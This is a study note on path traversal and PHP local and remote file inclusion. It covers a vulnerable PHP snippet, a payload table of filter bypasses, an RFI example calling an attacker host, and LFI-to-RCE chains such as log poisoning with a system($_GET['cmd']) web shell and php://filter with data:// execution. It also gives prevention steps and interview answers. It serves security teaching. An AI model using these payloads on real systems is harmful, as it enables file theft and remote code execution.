<!-- status: done -->
## WEB-SRV-01 · Path / Directory Traversal {#web-srv-01}


> **Level** Intermediate · **Prereqs** [Source→Sink](#web-fnd-03) · **Goal** escape the web root to read/write files.  
> **Lab** [PortSwigger Web Security Academy](https://portswigger.net/web-security/file-path-traversal)  
> **🔧 Payload bank** [Path Traversal](#web-hunt-20)

### At a glance
**Definition:** a vulnerability that lets an attacker read (and sometimes write or execute) files on the server by supplying a filename that climbs out of the intended directory with `../` sequences.
**Think of it like:** a luggage ticket that says "shelf 5, then up a floor, up another, into the manager's safe room."
**Maps to:** the ticket = a filename parameter · `../` = climbing out of the web root to the filesystem.
**Placement:** OWASP **2025 A01 Broken Access Control** (2021 A01) · **CWE-22**

### How it works
Normal `/images?filename=cat.png` serves an image; `/images?filename=../../../../etc/passwd` (or `filename=/etc/passwd`) returns the password file. Vulnerable PHP:
```php
$template = $_COOKIE['TEMPLATE'];
include ("/home/users/phpguru/templates/" . $template);   // user input into a file path
// Cookie: TEMPLATE=../../../../../../etc/passwd  →  root:x:0:0:root:/root:/bin/bash …
```

**Traversal vs file inclusion.** Path traversal *reads* files. When the file path feeds an `include`/`require`, it becomes **File Inclusion**, which can also *execute*: [HackTricks · PayloadsAllTheThings]
- **LFI (Local File Inclusion):** include a local file; escalates to RCE via log poisoning, `/proc/self/environ`, uploaded files, PHP session files, or PHP wrappers.
- **RFI (Remote File Inclusion):** include an attacker-hosted script, e.g. `?page=http://attacker/exploit.php` — needs `allow_url_include=On` (off by default in modern PHP).
- **PHP wrappers:** `php://filter/convert.base64-encode/resource=/etc/passwd` reads source as Base64; `data://`, `expect://`, `zip://`, `phar://` are other vectors.

### Impact
- **Confidentiality:** read files (`/etc/passwd`, configs, app source, `/proc/self/environ`, SSH keys, cloud creds).
- **Integrity / Availability:** in some cases write/delete files; **RCE** via LFI→log poisoning or RFI.
- Often chains with **SSRF** (internal path traversal via a proxy) and **file upload** (upload then include).

### Where to look
Parameters that name a file. HackTricks' top LFI parameters: `?cat= ?dir= ?action= ?page= ?file= ?document= ?root= ?pg= ?template= ?php_path= ?doc= ?download=` and any export / "view" / log-viewer / language-selector feature that retrieves from the filesystem. [HackTricks]

### How to find it
**Black-box:** try `../../../../etc/passwd`, `/etc/passwd`, `..\..\WINDOWS\win.ini`; if a filter blocks it, walk the bypass ladder below. **White-box:** find input passed to file APIs / `include`/`require`; check for a canonical-path base-dir check; monitor filesystem activity with a unique marker per page.

### Exploitation SOP
| Technique | Payload | Note |
|---|---|---|
| Regular (Linux / Windows) | `../../../../../../etc/passwd` · `..\..\..\windows\win.ini` | baseline read |
| Absolute path | `/etc/passwd` | when no base dir is prepended |
| **Non-recursive strip bypass** | `....//....//....//etc/passwd` (also `..././`, `....\/`, `....///`) | beats a `str_replace('../','')` that runs once | [HackTricks] |
| **URL / double-URL encoding** | `%2e%2e%2f…` ; double-encode `%252e%252e%252f` | when `.`/`/` are filtered (double-encode when it decodes once) | [HackTricks] |
| **Unicode / overlong UTF-8** | `%c0%ae%c0%ae%c0%af` · `%uff0e%uff0e%u2215` · `%u002e%u002e%u2215` | beats filters that only match ASCII `.`/`/` (IIS, some Java/.NET) | [PayloadsAllTheThings] |
| **PHP RFI / data wrappers** | `data://text/plain;base64,PD9waHA…` · `expect://id` · `php://input` (POST body) · `zip://shell.jpg%23payload.php` | turn an `include()` into RCE when `allow_url_include` or these wrappers are on | [PayloadsAllTheThings] |
| Start-of-path bypass | `/var/www/images/../../../etc/passwd` | when the input must *start with* the base dir |
| Approved-path prefix | `/expected/base/../../../etc/passwd` | when a regex requires a known prefix | [HackTricks] |
| **Null byte** (legacy) | `../../../etc/passwd%00.png` | drops an appended extension; PHP < 5.3.4 | [HackTricks] |
| Path truncation (legacy) | `/etc/passwd/.`, `/etc/passwd//`, `/etc/./passwd`, trailing `/.` ×N | defeat an appended `.php` | [HackTricks] |
| **PHP filter (source read)** | `php://filter/convert.base64-encode/resource=index.php` | leak source code as Base64 | [HackTricks] |
| **LFI → RCE** | poison Apache/SSH logs or `/proc/self/environ` with PHP, then include it; or include an uploaded/session file | escalate read to code execution | [HackTricks] |

**Deep-dive techniques [TryHackMe: File Inclusion & Path Traversal room].**

*PHP filter categories* (pipe any file through `php://filter/<filter>/resource=<file>`):

| Category | Filters |
|---|---|
| String | `string.rot13`, `string.toupper`, `string.tolower`, `string.strip_tags` |
| Conversion | `convert.base64-encode` / `-decode`, `convert.quoted-printable-encode` / `-decode` |
| Compression | `zlib.deflate`, `zlib.inflate` |
| Encryption | `mcrypt`, `mdecrypt` (deprecated) |

- **`php://filter` + `data://` → RCE:** `php://filter/convert.base64-decode/resource=data://plain/text,<BASE64-of-PHP>` — the server base64-decodes then executes your PHP (e.g. a `system($_GET['cmd'])` web shell). *Caveat:* don't put `&cmd=whoami` in the form field itself — it gets encoded into the base64 and corrupts it; pass `cmd` as a separate query param.
- **Session-file LFI → RCE:** inject PHP via a reflected param that lands in your session (e.g. `?page=<?php phpinfo(); ?>`), then include your session file `?page=/var/lib/php/sessions/sess_<PHPSESSID>` (take `PHPSESSID` from your cookie).
- **Log poisoning → RCE:** plant PHP in the `User-Agent`/`Referer` (or via `nc MACHINE 80` then type `<?php system($_GET['cmd']); ?>`), then include `?page=/var/log/apache2/access.log`.
- **Base-directory breakout:** when the code *requires* the base dir **and** strips `../..`, use extra slashes — `/var/www/html/..//..//..//etc/passwd` — `..//..//` navigates up identically but doesn't match the blocked `../..` literal.
- **`str_replace('../','')` bypass:** `....//` collapses to `../` after one strip; or URL-encode `%2e%2e%2f` / double-encode `%252e%252e%252f`.

### Vulnerable vs secure code
```java
// ✅ canonicalise, then confirm the path stays inside the base directory
if (file.getCanonicalPath().startsWith(BASE_DIRECTORY)) { /* process file */ }
```

### Prevention
Best: don't pass user input to filesystem APIs. If unavoidable, layer: (1) allow-list the filename (or restrict to alphanumerics); (2) after validating, **canonicalise** the path (`realpath`/`getCanonicalPath`) and verify it still sits inside the base directory — decode fully *before* this check so encoded traversal can't slip through; (3) for inclusion, disable `allow_url_include`/`allow_url_fopen`, and never build an `include` path from input. Keep PHP patched (kills null-byte/truncation).

### Tools, commands & labs
Burp Intruder with traversal/LFI wordlists; **ffuf**/**gobuster** for parameter and file discovery; **LFISuite**, **fimap**, **dotdotpwn**; CyberChef for encoding. Directory Traversal slide deck; PortSwigger file-path-traversal labs; TryHackMe *File Inclusion / Path Traversal*.

### Interview Q&A
**Q: How do you find and fix path traversal?** "I test file-name parameters with `../../../etc/passwd` and encoded or double-encoded variants, and bypasses like `....//` or a null byte. The fix is an allow-list plus canonicalising the path and checking it still sits inside the intended base directory before opening it."

### Interview add-on
**Q: Difference between path traversal, LFI and RFI?** "Path traversal reads files with `../`. LFI is when that path feeds an `include`, so a local file is executed — and it escalates to RCE via log poisoning or PHP `php://filter`/wrappers. RFI includes a remote attacker-hosted script, which needs `allow_url_include` on. The fix is the same: don't build file/include paths from input; if you must, allow-list and canonicalise with a base-dir check."

### Revision box
- Path traversal = `../` escapes the web root to read files (CWE-22); with `include` it becomes **LFI/RFI** (→ RCE).
- Bypass ladder: `....//` · `%2e%2e%2f` / double-encode · absolute · start-of-path/approved-prefix · `%00` · path truncation.
- PHP tricks: `php://filter` (read source), log poisoning / `/proc/self/environ` (LFI→RCE), RFI needs `allow_url_include`.
- Fix: **allow-list + canonicalise + base-dir check**; disable URL include; patch PHP.

☐ File-by-name feature? ☐ `../` returns a system file? ☐ Which bypass is needed? ☐ Does it feed `include` (LFI/RFI)? ☐ Canonical-path check in place?

### Common mistakes & conflicts
- Stripping `../` once (defeated by `....//`).
- Validating the start of the path only (defeated by `/base/../../etc/passwd`).
- Checking the path *before* decoding (defeated by `%2e%2e%2f` / double-encoding).

### Related topics
[WEB-SRV-03 · File Upload](#web-srv-03) (upload-then-include) · [WEB-INJ-07 · XXE](#web-inj-07) (also reads files) · [WEB-SRV-02 · SSRF](#web-srv-02) (internal traversal) · [WEB-SRV-08 · Information Disclosure](#web-srv-08)

### Sources
Directory Traversal slide deck · Web_Security_Complete_Reference.docx (ch.5) · Web_Security_SUPER_Study_Note.md (§5) · Web_Security_Cheat_Sheet.md (#5) · [HackTricks] File Inclusion/Path Traversal + PayloadsAllTheThings (LFI/RFI, wrappers, bypass ladder, top params) · [TryHackMe: File Inclusion & Path Traversal room] (PHP filter categories, `php://filter`+`data://` RCE chain, session-file & log-poisoning RCE, `..//..//` base-dir breakout)
